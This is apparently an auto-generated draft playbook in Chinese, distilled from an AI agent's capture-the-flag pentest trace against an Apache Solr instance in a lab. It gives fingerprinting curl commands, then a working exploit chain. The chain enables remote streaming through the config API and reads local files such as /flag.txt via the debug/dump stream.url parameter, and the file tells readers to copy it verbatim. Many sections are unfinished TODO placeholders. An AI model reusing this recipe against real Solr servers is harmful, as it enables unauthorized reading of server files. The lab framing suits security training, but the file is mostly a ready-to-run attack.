---
name: draft/web-ccfe56
description: TODO 一句话说明「web-ccfe56」这类题的解法骨架
when_to_use: TODO 进入信号（看到什么就该想起这条链）
categories: [web]
keywords: [TODO, TODO]
stages: [1. 侦察/指纹, 2. 影响证明/取证, 3. 侦察/指纹（复测 1）, 4. 漏洞验证/PoC, 5. 影响证明/取证（复测 1）]
profile: pentest
source: trace-web-ccfe56-deepseek-v4.1-flash-20261116-165450.jsonl
---

> 草稿：由 `scripts/harvest_chain.py` 从 trace 自动生成，覆盖 5 个阶段、7 个动作。
> 补完每个阶段的「判据」和「失败分支」后，把文件从 `chains/_drafts/` 移到 `chains/<方向>/`。

## 触发信号（看到这些就该想起这条链）

- 实测指纹：`默认页标题 Solr Admin`
- 实测指纹：`响应字段 version: 1.8.0_342 25.342-b07`
- 实测指纹：`响应字段 version: 1.8`
- 侦察动作：`curl -s -i http://host.docker.internal:8983/solr/ | head -60`

认出产品/版本（看 `Server`/`X-Powered-By` 头、默认页标题、报错页、banner）后，再按下面的阶段打。

## 关键 payload（最后一次利用，原样照抄）

```bash
curl -s "http://host.docker.internal:8983/solr/demo/debug/dump?param=ContentStreams&stream.url=file:///flag.txt"; echo; echo ===; curl -s "http://host.docker.internal:8983/solr/demo/select?q=*:*&wt=json" | head -c 500
```

## 判据（怎么知道打成了）

> Solr 8.2.0 CVE-2019-17558: POST /solr/demo/config set requestParsers.enableRemoteStreaming=true，然后 GET /solr/demo/debug/dump?param=ContentStreams&stream.url=file:///flag.txt 返回 stream 内容 flag{…}

依据：`submit_flag` 的 `arguments.evidence`（模型自己写下的证据）。

## 实测记录（agent 自己的假设与死路）

- **HYPOTHESIS**：（本次 trace 没有 `update_plan` 记录）
- **RULED OUT**：（本题没有记录死路）

## 1. 侦察/指纹

动作：
- `curl -i -s http://host.docker.internal:8983/ | head -50`

判据：上次实测最后一步返回 `HTTP/1.1 302 Found | Location: http://host.docker.internal:8983/solr/ | Transfer-Encoding: chunked`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 2. 影响证明/取证

动作：
- `pentest/endpoint-state-proof`

判据：TODO 怎么确认这一步真的成功了（能说出具体证据）

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 3. 侦察/指纹（复测 1）

动作：
- `curl -s -i http://host.docker.internal:8983/solr/ | head -60`
- `{"query": "solr", "limit": 4}`
- `curl -s "http://host.docker.internal:8983/solr/admin/cores?indexInfo=false&wt=json" | head -c 2000; echo; echo ---; curl -s "http://host.…`

判据：上次实测最后一步返回 `{ | "responseHeader":{ | "status":0,`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 4. 漏洞验证/PoC

动作：
- `curl -s -X POST "http://host.docker.internal:8983/solr/demo/config" -H 'Content-Type: application/json' --data-binary '{"set-property":{"…`

判据：上次实测最后一步返回 `{ | "responseHeader":{ | "status":0,`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 5. 影响证明/取证（复测 1）

动作：
- `curl -s "http://host.docker.internal:8983/solr/demo/debug/dump?param=ContentStreams&stream.url=file:///flag.txt"; echo; echo ===; curl -s…`

判据：上次实测最后一步返回 `{ | "responseHeader":{ | "status":0,`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么
